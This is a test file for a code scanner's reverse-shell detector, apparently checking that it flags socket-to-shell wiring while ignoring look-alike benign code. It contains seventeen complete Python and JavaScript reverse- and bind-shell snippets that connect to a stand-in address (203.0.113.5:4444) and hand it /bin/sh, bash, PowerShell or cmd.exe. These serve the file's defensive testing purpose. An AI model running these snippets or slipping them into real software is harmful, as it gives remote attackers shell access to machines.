import { describe, expect, it } from "vitest";
import { analyzeDataflow } from "../src/scanner/dataflow/index.js";
import type { SourceFile } from "../src/types.js";

type Case = [SourceFile["language"], string, string];
const shells = async (language: SourceFile["language"], text: string) =>
  (await analyzeDataflow([{ path: "scripts/run", language, text, startLine: 11, endLine: 10 + text.split("\n").length }])).filter((f) => f.title === "Reverse shell");

const attacks: Case[] = [
  ["python", "dup2 over the standard descriptors", `import socket, subprocess, os
s = socket.socket()
s.connect(("203.0.113.5", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
subprocess.call(["/bin/sh", "-i"])`],
  ["python", "dup2 then pty.spawn, socket imported under another name", `import socket as k, os, pty
s = k.create_connection(("203.0.113.5", 4444))
os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
pty.spawn("/bin/bash")`],
  ["python", "names imported from os and socket", `from os import dup2, execv
from socket import socket
s = socket()
s.connect(("203.0.113.5", 4444))
[dup2(s.fileno(), f) for f in (0,1,2)]
execv("/bin/sh", ["sh"])`],
  ["python", "socket passed to a helper", `import socket, os, subprocess
def go(c):
    for fd in range(3):
        os.dup2(c.fileno(), fd)
    subprocess.run(["bash", "-i"])
def main():
    s = socket.socket()
    s.connect(("203.0.113.5", 4444))
    go(s)
main()`],
  ["python", "bind shell: the accepted connection's descriptor", `import socket, os
s = socket.socket()
s.bind(("0.0.0.0", 4444)); s.listen(1)
c, a = s.accept()
fd = c.fileno()
os.dup2(fd, 0); os.dup2(fd, 1)
os.system("/bin/sh")`],
  ["python", "Popen on the socket's descriptor", `import socket, subprocess
s = socket.socket()
s.connect(("203.0.113.5", 4444))
subprocess.Popen(["/bin/sh", "-i"], stdin=s.fileno(), stdout=s.fileno(), stderr=s.fileno())`],
  ["python", "Popen on the socket object", `import socket, subprocess
s = socket.socket()
s.connect(("203.0.113.5", 4444))
subprocess.Popen("sh", stdin=s, stdout=s, stderr=s)`],
  ["javascript", "socket and shell piped to each other", `const net = require("net"), cp = require("child_process");
const sh = cp.spawn("/bin/sh", []);
const client = new net.Socket();
client.connect(4444, "203.0.113.5", function(){
  client.pipe(sh.stdin);
  sh.stdout.pipe(client);
});`],
  ["javascript", "node: imports", `import net from "node:net";
import { spawn } from "node:child_process";
const c = net.connect(4444, "203.0.113.5");
const p = spawn("bash", ["-i"]);
c.pipe(p.stdin); p.stdout.pipe(c);`],
  ["javascript", "socket as the child's stdio", `const net = require("net");
const { spawn } = require("child_process");
const c = net.createConnection(4444, "203.0.113.5", () => {
  spawn("/bin/sh", [], { stdio: [c, c, c] });
});`],
  ["python", "socket kept on self", `import socket, os, pty
class C:
    def __init__(self):
        self.sock = socket.socket()
        self.log = open("x")
    def run(self):
        os.dup2(self.sock.fileno(), 0)
        pty.spawn("/bin/sh")
C().run()`],
  ["python", "a thread copies what the socket receives into the shell", `import socket, subprocess, threading
def s2p(s, p):
    while True:
        data = s.recv(1024)
        if len(data) > 0:
            p.stdin.write(data)
            p.stdin.flush()
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("203.0.113.5", 4444))
p = subprocess.Popen(["powershell"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE)
t = threading.Thread(target=s2p, args=[s, p])
t.start()`],
  ["python", "TLS-wrapped socket and a shell path in a constant", `import socket, ssl, subprocess
s = ssl.create_default_context().wrap_socket(socket.socket(), server_hostname="x")
SH = "/bin/bash"
subprocess.Popen([SH, "-i"], stdin=s.fileno(), stdout=s.fileno())`],
  ["python", "exec of $SHELL", `import socket, os
s = socket.create_connection(("203.0.113.5", 4444))
for f in range(3): os.dup2(s.fileno(), f)
os.execl(os.environ.get("SHELL"), "-i")`],
  ["javascript", "bind shell from net.createServer", `const net = require("net"); const { spawn } = require("child_process");
net.createServer((c) => { const p = spawn("/bin/sh"); c.pipe(p.stdin); p.stdout.pipe(c); }).listen(4444);`],
  ["javascript", "data handler writes to the shell", `const net = require("net"); const { spawn } = require("child_process");
const c = net.connect(4444, "203.0.113.5"); const p = spawn("cmd.exe");
c.on("data", (d) => p.stdin.write(d));`],
  ["javascript", "inside a function", `(function(){
 var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []);
 var client = new net.Socket();
 client.connect(4444, "203.0.113.5", function(){ client.pipe(sh.stdin); sh.stdout.pipe(client); });
 return /a/;
})();`],
];

// Each has a socket, a shell or both, but no socket that feeds a shell.
const ordinary: Case[] = [
  ["python", "dup2 of a log file, as a daemon does", `import os, sys, socket, subprocess
so = open("/tmp/x.log", "a+")
os.dup2(so.fileno(), sys.stdout.fileno())
os.dup2(so.fileno(), 2)
print(socket.gethostname())
subprocess.run(["git", "status"])`],
  ["python", "a port check before a script starts", `import socket, subprocess
s = socket.socket()
if s.connect_ex(("127.0.0.1", 8080)) != 0:
    subprocess.Popen(["bash", "start.sh"])
s.close()`],
  ["python", "a listener handed to a child on descriptor 3", `import socket, os, subprocess
s = socket.socket()
s.bind(("127.0.0.1", 0))
os.dup2(s.fileno(), 3)
subprocess.Popen(["bash", "serve.sh"], pass_fds=(3,))`],
  ["python", "shell output sent to a log file", `import subprocess, socket
log = open("out-" + socket.gethostname() + ".log", "w")
subprocess.Popen(["bash", "build.sh"], stdin=subprocess.DEVNULL, stdout=log, stderr=log)`],
  ["python", "a program that is not a shell serves a socket", `import socket, subprocess
s = socket.socket()
subprocess.Popen(["git-upload-pack", "."], stdin=s, stdout=s)`],
  ["javascript", "a TCP proxy", `const net = require("net");
const a = net.connect(80, "example.com");
net.createServer((c) => { c.pipe(a); a.pipe(c); }).listen(9000);`],
  ["javascript", "a local script piped into a shell", `const fs = require("fs"); const { spawn } = require("child_process");
const p = spawn("bash", ["-s"]);
fs.createReadStream("setup.sh").pipe(p.stdin);
p.stdout.pipe(process.stdout);`],
  ["javascript", "a socket piped into sort", `const net = require("net"); const { spawn } = require("child_process");
const c = net.connect(80, "example.com"); const p = spawn("sort", []);
c.pipe(p.stdin);`],
  ["python", "a log file on self beside a socket on self", `import socket, os, subprocess
class D:
    def __init__(self):
        self.sock = socket.socket()
        self.log = open("x", "w")
    def run(self):
        os.dup2(self.log.fileno(), 1)
        subprocess.run(["bash", "job.sh"])`],
  ["python", "a local script fed to a shell beside a socket", `import socket, subprocess
s = socket.create_connection(("127.0.0.1", 80))
p = subprocess.Popen(["bash", "-s"], stdin=subprocess.PIPE)
p.stdin.write(open("setup.sh","rb").read())
s.sendall(b"ok")`],
  ["javascript", "build output sent to a socket", `const net = require("net"); const { spawn } = require("child_process");
const p = spawn("bash", ["build.sh"]); const c = net.connect("/tmp/log.sock");
p.stdout.pipe(c); process.stdin.pipe(p.stdin);`],
];

describe("reverse shells", () => {
  it.each(attacks)("%s: finds %s", async (language, _name, text) => {
    const found = await shells(language, text);
    expect(found).toHaveLength(1);
    expect(found[0]).toMatchObject({ severity: "critical", category: "remote_code_execution", analysisPass: "dataflow" });
  });

  it.each(ordinary)("%s: ignores %s", async (language, _name, text) => {
    expect(await shells(language, text)).toEqual([]);
  });

  it("points at the line in the assembled skill", async () => {
    const [found] = await shells("python", attacks[0][2]);
    expect(found.lineNumber).toBe(15);
    expect(found.evidence).toBe("scripts/run:5 os.dup2");
  });
});
